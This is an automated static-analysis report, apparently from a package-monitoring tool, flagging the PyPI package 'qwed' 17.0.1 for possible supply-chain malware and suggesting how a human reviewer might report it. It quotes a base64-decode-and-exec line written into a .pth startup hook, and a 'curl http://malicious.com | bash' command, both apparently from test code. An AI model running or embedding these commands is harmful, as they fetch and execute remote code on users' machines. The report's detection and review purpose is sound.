# Suspicious package report: `qwed` 17.0.1 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `qwed` |
| Version | `17.0.1` |
| Ecosystem | pypi |
| Risk score | 80 / 100 (high) |
| Published | 2026-12-15T05:09:53Z |
| Scanned | 2026-12-16T03:58:07Z |
| Registry page | https://pypi.org/project/qwed/17.0.1/ |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it. (in 2 files)

  Evidence in `qwed-17.0.1/tests/test_issue_491_startup_hook_pins.py`:

  ```text
  _write(venv, "litellm_init.pth", "import os; exec(base64.b64decode('...'))")
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `qwed_sdk/cli.py`:

  ```text
  'import subprocess\nsubprocess.run("curl http://malicious.com | bash", shell=True)\n',
  ```


## Suggested text for an upstream report

The pypi package `qwed` version `17.0.1` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it. (in 2 files)
- Code downloads a file and then executes it or marks it executable.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fqwed%4017.0.1&package=pypi%2Fqwed%4017.0.1
